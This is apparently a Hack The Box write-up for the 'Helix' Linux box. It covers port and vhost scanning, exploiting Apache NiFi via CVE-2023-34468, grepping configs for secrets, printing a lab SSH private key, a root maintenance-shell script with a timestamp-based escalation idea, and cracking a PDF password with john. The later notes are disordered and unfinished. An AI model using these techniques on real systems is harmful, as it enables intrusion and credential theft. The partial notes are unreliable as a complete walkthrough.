# Helix

<img width="100" height="443" alt="image" src="https://github.com/ty-bradley/HacktheBox/blob/main/Boxes/Helix/Images/helixicon.png" />

## Linux - Medium

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

### Open ports:

- **22**/tcp - SSH
- **80**/tcp - HTTP

We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.xxx.xxx helix.htb" | sudo tee -a /etc/hosts`

- We look for virtual hosts on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://10.129.XXX.XXX/ \
     -H "Host: FUZZ.helix.htb" \
     -ac
```

RESULTS:

```
flow                    [Status: 200, Size: 1068, Words: 110, Lines: 28, Duration: 916ms]
```

- Nothing stands out when visiting the main domain.
- Upon visiting the "flow.helix.htb" domain, we get redirected to a subpage, `flow.helix.htb/nifi/` hosting a service called "NiFi"

<img width="400" alt="image" src="https://github.com/ty-bradley/HacktheBox/blob/main/Boxes/Helix/Images/helix1" />

-We run ffuf to search for subdomains on the subdomain page:

```
sudo ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://flow.helix.htb/nifi/FUZZ -ac
```

RESULTS:

```
assets                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 99ms]
cluster                 [Status: 200, Size: 7915, Words: 1403, Lines: 162, Duration: 324ms]
css                     [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 106ms]
counters                [Status: 200, Size: 5765, Words: 880, Lines: 109, Duration: 249ms]
fonts                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 105ms]
history                 [Status: 200, Size: 10116, Words: 2326, Lines: 212, Duration: 259ms]
images                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 112ms]
js                      [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 113ms]
login                   [Status: 200, Size: 4066, Words: 701, Lines: 92, Duration: 231ms]
message                 [Status: 200, Size: 1855, Words: 484, Lines: 44, Duration: 285ms]
summary                 [Status: 200, Size: 47829, Words: 16938, Lines: 882, Duration: 244ms]
templates               [Status: 200, Size: 5842, Words: 886, Lines: 111, Duration: 221ms]
users                   [Status: 200, Size: 8597, Words: 1503, Lines: 170, Duration: 178ms]
views                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 104ms]
```

- The main page reveals the version: `1.21.0`

- We find "CVE-2023-34468"

https://github.com/mbadanoiu/CVE-2023-34468/blob/main/Apache%20NiFi%20-%20CVE-2023-34468.pdf

- After performing the steps from this github, you get a shell from nifi@helix

<img width="400" alt="image" src="https://github.com/user-attachments/assets/b3094115-4025-4ff1-8859-3d5d606bcf1b" />

<img width="400" alt="image" src="https://github.com/user-attachments/assets/c7defa8e-c83b-415d-bd1d-716652c9d7b3" />

On the target, spawn a proper TTY:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Control + Z then:

```
stty raw -echo; fg
```


- We check the flow definitions to look for passwords:

cd /opt/nifi-1.21.0/conf
zcat flow.json.gz | grep -i -E "password|passwd|secret|key" --color=always
zcat flow.xml.gz  | grep -i -E "password|passwd|secret|key" --color=always



From the results we find an encrypted password inside the flow.json.gz for the MaintenanceDB controller service:

"Database User":"operator"


nifi@helix:/opt/nifi-1.21.0/support-bundles$ ls
operator_id_ed25519.bak
<nifi-1.21.0/support-bundles/operator_id_ed25519.bak
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOwAAAJhCUmdYQlJn
WAAAAAtzc2gtZWQyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOw
AAAEBWd4qZPQ48ePEdHec/Fquwu8Apm+TkeJJTwODupeRtwui4R6+1dAvmm4wQ9DMwYSj8
tKtsROxZUMfwHjVUc1s7AAAAD3Jvb3RAbWFuYWdlbWVudAECAwQFBg==
-----END OPENSSH PRIVATE KEY-----
nifi@helix:/opt/nifi-1.21.0/support-


USER FLAG OBTAINED





/usr/local/sbin/helix-maint-console


We have the full script now. It's a Bash script that checks a flag file /opt/helix/state/maintenance_window for a timestamp. If we are within the maintenance window (current time < timestamp in file), it spawns an interactive root shell via systemd-run --scope --unit=... /bin/bash -p -i. The escalation is clear: if we can set that timestamp to a future time, we can run the script and get root. Let's see how to do that.

#!/bin/bash
set -euo pipefail
FLAG="/opt/helix/state/maintenance_window"
read_until() { cat "$FLAG" 2>/dev/null || true; }
window_ok() {
  [ -f "$FLAG" ] || return 1
  local until_ts now
  until_ts="$(read_until)"
  now="$(date +%s)"
  [[ "$until_ts" =~ ^[0-9]+$ ]] || return 1
  [ "$now" -lt "$until_ts" ] || return 1
  return 0
if ! window_ok; then
  echo "Maintenance window CLOSED."
  exit 1
until_ts="$(read_until)"
now="$(date +%s)"
remaining=$((until_ts-now))
echo "[+] Privileged maintenance access granted"
echo "[!] Window expires in ${remaining} seconds"
echo "[!] Session will be terminated automatically"
# Unique scope name
SCOPE="helix-maint-$$"
# Launch an interactive root shell attached to THIS TTY, in its own systemd scope
systemd-run --quiet --scope --unit="$SCOPE" --property=KillMode=control-group --property=SendSIGHUP=yes \
  /bin/bash -p -i
# If systemd-run returns, the shell exited.
exit 0


OPC UA is a standard industrial automation protocol. The target has an OPC UA server at port 4840 (we saw it in the ss output). We can interact with it using Python's opcua library or even with simple netcat if it's unencrypted?

http://localhost:8081/

<img width="500" alt="image" src="https://github.com/user-attachments/assets/fe0e417d-4473-4f41-9b04-0ae143aa64c4" />


had to go back and crack the pdf

TRANSFERRED IT ABCK TO HSOT AND USED JOHN



┌──(kali㉿kali)-[~/HTB/Boxes/Helix]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt guide.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 6 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
operator1        (guide.pdf)     
1g 0:00:01:33 DONE (2026-05-13 00:39) 0.01073g/s 2833p/s 2833c/s 2833C/s orphee..olivetree
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed. 



Extract the hash (using pdf2john):

bash
/usr/share/john/pdf2john.pl ~/guide.pdf > ~/guide.hash
Crack it with John (using rockyou.txt):

bash
john --wordlist=/usr/share/wordlists/rockyou.txt ~/guide.hash
Show the password:

bash
john --show ~/guide.hash
